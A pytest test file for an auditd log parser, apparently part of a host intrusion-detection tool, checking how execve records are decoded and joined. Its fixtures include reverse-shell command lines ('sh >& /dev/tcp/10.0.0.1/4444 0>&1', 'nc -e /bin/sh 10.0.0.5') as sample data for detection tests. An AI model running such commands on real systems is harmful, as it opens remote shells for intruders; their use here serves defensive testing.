import os
import re

import pytest
from auditd_source import _EXECVE_NAMES, parse_event, _parse_kv, _parse_msg_ts

_RULES = os.path.abspath(
    os.path.join(
        os.path.dirname(__file__), "..", "..", "..", "deploy", "audit", "sentinel.rules"
    )
)

SYSCALL = (
    "type=SYSCALL msg=audit(1700000000.123:4567): arch=c000003e syscall=59 "
    "success=yes exit=0 ppid=1000 pid=1234 auid=0 uid=0 gid=0 "
    'comm="bash" exe="/usr/bin/bash" key="exec"'
)
EXECVE = (
    'type=EXECVE msg=audit(1700000000.123:4567): argc=3 a0="/bin/bash" a1="-c" a2="id"'
)


def test_parse_kv_handles_quoted_values():
    kv = _parse_kv(SYSCALL)
    assert kv["syscall"] == "59"
    assert kv["comm"] == "bash"
    assert kv["exe"] == "/usr/bin/bash"


def test_parse_msg_ts_is_iso_utc():
    assert _parse_msg_ts("audit(1700000000.123:4567)").startswith("2023-11-14T")
    assert _parse_msg_ts("audit(1700000000.123:4567)").endswith("+00:00")


def test_parse_event_builds_hostevent():
    ev = parse_event([SYSCALL, EXECVE])
    assert ev is not None
    assert ev["event_type"] == "execve"
    assert ev["pid"] == 1234
    assert ev["uid"] == 0
    assert ev["comm"] == "bash"
    assert ev["exe"] == "/usr/bin/bash"
    assert ev["args"] == ["/bin/bash", "-c", "id"]
    assert ev["raw"] == "\n".join([SYSCALL, EXECVE])


def test_parse_event_ignores_non_execve():
    line = 'type=SYSCALL msg=audit(1700000000.123:9): syscall=2 pid=5 uid=0 comm="cat"'
    assert parse_event([line]) is None


def test_hex_encoded_execve_arg_is_decoded():
    payload = "sh >& /dev/tcp/10.0.0.1/4444 0>&1"
    syscall = 'type=SYSCALL msg=audit(1700000000.1:1): syscall=59 pid=5 uid=0 comm="sh" exe="/bin/sh"'
    execve = f'type=EXECVE msg=audit(1700000000.1:1): argc=3 a0="sh" a1="-c" a2={payload.encode().hex()}'
    ev = parse_event([syscall, execve])
    assert ev["args"] == ["sh", "-c", payload]


def test_quoted_hexlike_arg_stays_literal():
    syscall = 'type=SYSCALL msg=audit(1.1:1): syscall=59 pid=1 uid=0 comm="x" exe="/x"'
    execve = 'type=EXECVE msg=audit(1.1:1): argc=1 a0="deadbeef"'
    ev = parse_event([syscall, execve])
    assert ev["args"] == ["deadbeef"]


def test_hex_encoded_comm_is_decoded():
    weird = "ev il"
    syscall = f'type=SYSCALL msg=audit(1.1:1): syscall=59 pid=1 uid=0 comm={weird.encode().hex()} exe="/x"'
    ev = parse_event([syscall])
    assert ev["comm"] == weird


def test_malformed_pid_uid_does_not_crash():
    syscall = (
        'type=SYSCALL msg=audit(1.1:1): syscall=59 pid=abc uid=xyz comm="x" exe="/x"'
    )
    ev = parse_event([syscall])
    assert ev["pid"] == 0 and ev["uid"] == 0


def test_unparseable_timestamp_is_empty_not_fabricated():
    syscall = 'type=SYSCALL msg=audit(BROKEN): syscall=59 pid=1 uid=0 comm="x" exe="/x"'
    ev = parse_event([syscall])
    assert ev["timestamp"] == ""


def test_rules_artifact_only_arms_syscalls_the_parser_consumes():
    """deploy/audit/sentinel.rules and parse_event are a contract: rules for
    syscalls outside _EXECVE_NAMES emit records the pipeline silently
    drops. Adding a syscall to the ruleset requires teaching the parser first.
    """
    with open(_RULES) as fh:
        rules = [ln.strip() for ln in fh if ln.strip().startswith("-a")]
    assert rules, "sentinel.rules must arm at least one audit rule"
    for rule in rules:
        m = re.search(r"-S\s+(\S+)", rule)
        assert m, f"audit rule without a syscall filter: {rule}"
        for syscall in m.group(1).split(","):
            assert (
                syscall in _EXECVE_NAMES
            ), f"{syscall!r} armed in sentinel.rules but parse_event drops it"
        assert "-k sentinel_exec" in rule, rule


def test_golden_record_as_emitted_under_the_rules_parses():
    """A SYSCALL+EXECVE pair shaped exactly like auditd output under the
    shipped ruleset (key="sentinel_exec") must build a HostEvent."""
    syscall = (
        "type=SYSCALL msg=audit(1751900000.123:99): arch=c000003e syscall=59 "
        "success=yes exit=0 ppid=1000 pid=1001 auid=1000 uid=1000 gid=1000 "
        'comm="nc" exe="/usr/bin/nc" key="sentinel_exec"'
    )
    execve = (
        "type=EXECVE msg=audit(1751900000.123:99): argc=4 "
        'a0="nc" a1="-e" a2="/bin/sh" a3="10.0.0.5"'
    )
    ev = parse_event([syscall, execve])
    assert ev is not None
    assert ev["comm"] == "nc"
    assert ev["exe"] == "/usr/bin/nc"
    assert ev["args"] == ["nc", "-e", "/bin/sh", "10.0.0.5"]


def test_lineage_fields_are_carried():
    syscall = SYSCALL.replace("auid=0", "ses=12 auid=0")
    cwd = f'type=CWD msg=audit(1700000000.123:4567): cwd={"/srv/my app".encode().hex()}'
    ev = parse_event([syscall, EXECVE, cwd])
    assert (ev["ppid"], ev["ses"], ev["cwd"]) == (1000, 12, "/srv/my app")
    assert ev["success"] is True


def test_missing_or_unset_lineage_is_none_not_a_guess():
    daemon = SYSCALL.replace("auid=0", "ses=4294967295 auid=0")
    assert parse_event([daemon, EXECVE])["ses"] is None
    bare = 'type=SYSCALL msg=audit(1.1:1): syscall=59 pid=5 uid=0 comm="x" exe="/x"'
    ev = parse_event([bare])
    assert (ev["ppid"], ev["ses"], ev["cwd"]) == (None, None, None)


_EXEC = "msg=audit(1700000000.1:10):"
_SYSCALL = (
    f'type=SYSCALL {_EXEC} syscall=59 success=yes pid=2 uid=0 comm="nc" exe="/bin/nc"'
)


def test_a_command_line_spread_over_records_is_read_whole():
    """The kernel starts a new record every 7500 bytes, so padding a command
    must not push its other arguments out of sight."""
    event = parse_event(
        [
            _SYSCALL,
            f'type=EXECVE {_EXEC} argc=4 a0="nc" a1="-e" a2="/bin/sh"',
            f'type=EXECVE {_EXEC} a3="{"x" * 7000}"',
        ]
    )
    assert event["args"] == ["nc", "-e", "/bin/sh", "x" * 7000]
    assert event["args_partial"] is False


def test_a_long_argument_is_joined_from_its_pieces():
    text = "é" * 3000 + "/dev/tcp/"
    encoded = text.encode().hex().upper()
    event = parse_event(
        [
            _SYSCALL,
            f'type=EXECVE {_EXEC} argc=3 a0="nc" a1_len={len(encoded)} a1[0]={encoded[:5002]}',
            f'type=EXECVE {_EXEC} a1[1]={encoded[5002:]} a2="/bin/sh"',
        ]
    )
    assert event["args"] == ["nc", text, "/bin/sh"]
    assert event["args_partial"] is False


def test_a_lost_record_is_reported_and_the_rest_still_judged():
    event = parse_event([_SYSCALL, f'type=EXECVE {_EXEC} argc=3 a0="nc" a2="/bin/sh"'])
    assert event["args"] == ["nc", "/bin/sh"]
    assert event["args_partial"] is True
    event = parse_event(
        [_SYSCALL, f'type=EXECVE {_EXEC} argc=2 a0="nc" a1_len=9000 a1[1]="tail"']
    )
    assert event["args_partial"] is True


def test_an_argument_cannot_pass_for_another():
    event = parse_event(
        [_SYSCALL, f'type=EXECVE {_EXEC} argc=2 a0="nc" a1="a0=ls,a2=x"']
    )
    assert event["args"] == ["nc", "a0=ls,a2=x"]


@pytest.mark.parametrize(
    "arch, number, key, seen",
    [
        ("c000003e", 59, "", True),
        ("c000003e", 322, "", True),
        ("40000003", 11, "", True),  # by a 32-bit program on the same host
        ("40000003", 358, "", True),
        ("c00000b7", 221, "", True),
        ("C00000B7", 281, "", True),
        ("c000003e", 11, "", False),  # there it is munmap
        ("40000003", 59, "", False),
        ("c00000b7", 59, "", False),
        ("c00000f3", 221, "sentinel_exec", True),  # an architecture not listed
        ("c000003e", 90, "other", False),
    ],
)
def test_program_starts_are_known_by_architecture(arch, number, key, seen):
    line = (
        f"type=SYSCALL msg=audit(1.0:1): arch={arch} syscall={number} success=yes "
        f'pid=2 uid=0 comm="nc" exe="/usr/bin/nc" key="{key}"'
    )
    execve = 'type=EXECVE msg=audit(1.0:1): argc=1 a0="nc"'
    assert (parse_event([line, execve]) is not None) is seen
